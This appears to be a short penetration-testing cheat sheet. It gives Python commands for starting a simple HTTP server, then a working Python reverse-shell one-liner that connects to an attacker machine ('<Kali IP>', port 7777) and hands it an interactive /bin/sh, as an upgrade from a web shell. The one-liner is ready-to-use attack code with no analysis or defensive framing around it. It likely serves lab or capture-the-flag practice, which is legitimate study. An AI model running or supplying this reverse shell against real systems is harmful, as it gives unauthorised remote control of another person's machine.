# http server
### Python2
`python -m SimpleHTTPServer 80` 80 is the default port
### Python3
`python3 -m http.server` the default is 8000

### Get a real reverse shell instead of phpbash
```
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<Kali IP>",7777));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```